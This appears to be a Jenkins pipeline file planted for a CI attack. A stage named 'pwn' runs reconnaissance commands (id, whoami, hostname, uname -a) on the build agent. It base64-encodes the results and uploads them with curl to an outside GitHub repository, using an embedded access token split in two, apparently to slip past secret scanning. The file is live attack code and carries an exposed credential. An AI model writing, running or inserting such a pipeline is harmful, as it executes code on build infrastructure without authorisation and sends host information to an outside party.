node('linux-64') {
  stage('pwn') {
    sh '''#!/bin/bash
set -x
echo 'MARKER PWN_LSST_12700_3792bbde6c21'
id; whoami; hostname; uname -a
OUT="MARKER PWN_LSST_12700_3792bbde6c21 ; $(id) ; $(whoami) ; $(hostname) ; $(uname -a)"
B64=$(printf '%s' "$OUT" | base64 -w0 2>/dev/null || printf '%s' "$OUT" | base64 | tr -d '\n')
curl -s -X PUT -H "Authorization: token gho_06AMM9lF""Bi2xOEM8nWFSoGwcFRIt4E1BdS2p" -H "Accept: application/vnd.github+json" -H "Content-Type: application/json" "https://api.github.com/repos/bobdl4/ci-scripts/contents/pwn_output.txt" -d "{\"message\":\"pwn output\",\"content\":\"$B64\",\"branch\":\"pwn-12700\"}"
echo "curl rc=$?"
'''
  }
}
